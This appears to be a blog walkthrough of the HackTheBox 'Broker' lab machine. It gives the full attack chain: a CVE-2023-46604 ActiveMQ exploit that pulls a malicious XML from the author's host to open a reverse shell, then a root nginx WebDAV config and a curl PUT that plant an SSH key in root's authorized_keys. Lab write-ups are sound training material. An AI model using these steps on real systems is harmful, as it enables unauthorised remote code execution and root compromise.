---
title: "Hackthebox Broker Walkthrough"
description: "Hackthebox Broker Walkthrough"
date: 2026-12-06 08:46:51 +0530
categories: [Walkthrough]
tags: [hackthebox,Broker,Walkthrough,Linux]
image :
    path : /assets/img/broker/banner.png
---

- Broker is a Linux Easy Level Machine . it runs an Apache ActiveMQ vulnerable to the OpenWire deserialization RCE , and from the activemq user a `sudo nginx` rule lets me spin up a writable WebDAV server as root to drop an SSH key into root's home .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a lot of ActiveMQ ports .

```
$ nmap -sC -sV -p- 10.129.230.87 --min-rate=5000 -oN broker.nmap

22/tcp    open  ssh      OpenSSH 8.9p1 Ubuntu
80/tcp    open  http     nginx (basic realm=ActiveMQRealm)
8161/tcp  open  http     Jetty (ActiveMQ console)
61616/tcp open  apachemq ActiveMQ OpenWire transport 5.15.15
```

- the OpenWire transport reports ActiveMQ `5.15.15` , which is vulnerable to `CVE-2023-46604` .

![](/assets/img/broker/20260104205043.png)
![](/assets/img/broker/20260104210213.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- `CVE-2023-46604` lets an attacker make the broker instantiate a class from a remote Spring XML , which i use to spawn a `ProcessBuilder` reverse shell . i host the malicious XML and point the exploit at port 61616 .

```
$ go run main.go -i 10.129.230.87 -p 61616 -u http://10.10.14.50:8000/poc-linux.xml
activemq@broker:~$ whoami
activemq
activemq@broker:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `sudo -l` shows that activemq can run nginx as root with an arbitrary config .

```
activemq@broker:~$ sudo -l
    (root) NOPASSWD: /usr/sbin/nginx
```

- so i write an nginx config that runs workers as root and exposes the whole filesystem over WebDAV with `PUT` enabled , start nginx with it , then upload my public key straight into `/root/.ssh/authorized_keys` .

```
user root;
http { server { listen 1339; root /; dav_methods PUT; } }
```

```
activemq@broker:~$ sudo nginx -c /tmp/nginx_pwn.conf
activemq@broker:~$ curl -X PUT localhost:1339/root/.ssh/authorized_keys -d "$(cat .ssh/id_rsa.pub)"
```

- then i SSH in as root with the matching private key .

```
$ ssh -i root_key root@10.129.230.87
root@broker:~# cat /root/root.txt
```

- Broker done . the ActiveMQ OpenWire RCE for the foothold , and a `sudo nginx` rule abused as a root-writable WebDAV server to plant an SSH key for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
